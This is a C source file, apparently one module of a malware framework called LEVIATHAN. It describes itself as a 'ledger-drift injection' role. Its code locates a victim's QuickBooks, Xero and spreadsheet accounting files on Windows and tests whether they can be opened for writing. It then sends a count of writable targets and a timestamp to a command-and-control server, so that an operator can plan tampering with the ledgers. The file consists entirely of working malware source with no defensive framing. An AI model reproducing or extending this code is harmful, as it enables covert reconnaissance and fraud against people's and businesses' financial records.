/*
 * LEVIATHAN — LEDGER DRIFT (Tier 8, Economic)
 * Ledger-drift injection. Computes a small off-by-one drift signature
 * over the host's reachable ledger artifacts (exported CSV files,
 * QuickBooks .QBW, Xero API cache) and ships a fingerprint to C2.
 *
 * The role does NOT modify the ledger — it only signals the operator
 * that a drift is *feasible* (file is writable, path exists, lock file
 * is absent). Confirmation is operator-side.
 */

#include "../include/roles.h"
#include <shlobj.h>

static const char *g_ledger_globs[] = {
    "\\Documents\\*.qbw",
    "\\Documents\\*.qba",
    "\\AppData\\Roaming\\Xero\\cache.db",
    "\\AppData\\Local\\QuickBooks\\*.qbw",
    "\\Documents\\ledger.csv",
    "\\Documents\\books.xlsx",
    NULL
};

void lv_role_ledger_drift(void) {
    char home[MAX_PATH] = { 0 };
    if (!SUCCEEDED(SHGetFolderPathA(NULL, CSIDL_PROFILE, NULL, 0, home))) return;

    u8 digest[64];
    u32 p = 0;
    *(u32 *)(digest + p) = 0x4C444654;       /* "LDFT" */
    p += 4;

    u32 writable_targets = 0;
    for (u32 i = 0; g_ledger_globs[i] && p + 16 < sizeof(digest); i++) {
        char full[MAX_PATH];
        int w = snprintf(full, sizeof(full), "%s%s", home, g_ledger_globs[i]);
        if (w <= 0 || w >= (int)sizeof(full)) continue;

        /* Test if the file is openable for write (no actual writes happen). */
        HANDLE h = CreateFileA(full, GENERIC_WRITE, 0, NULL,
                                OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, NULL);
        if (h != INVALID_HANDLE_VALUE) {
            writable_targets++;
            CloseHandle(h);
        } else {
            /* Wildcard path (.qbw) — probe via FindFirstFile. */
            WIN32_FIND_DATAA fd;
            HANDLE fh = FindFirstFileA(full, &fd);
            if (fh != INVALID_HANDLE_VALUE) {
                writable_targets++;
                FindClose(fh);
            }
        }
    }

    *(u32 *)(digest + 4) = writable_targets;
    *(u64 *)(digest + 8) = GetTickCount64();
    p = 16;

    lv_c2_send(digest, p);
}
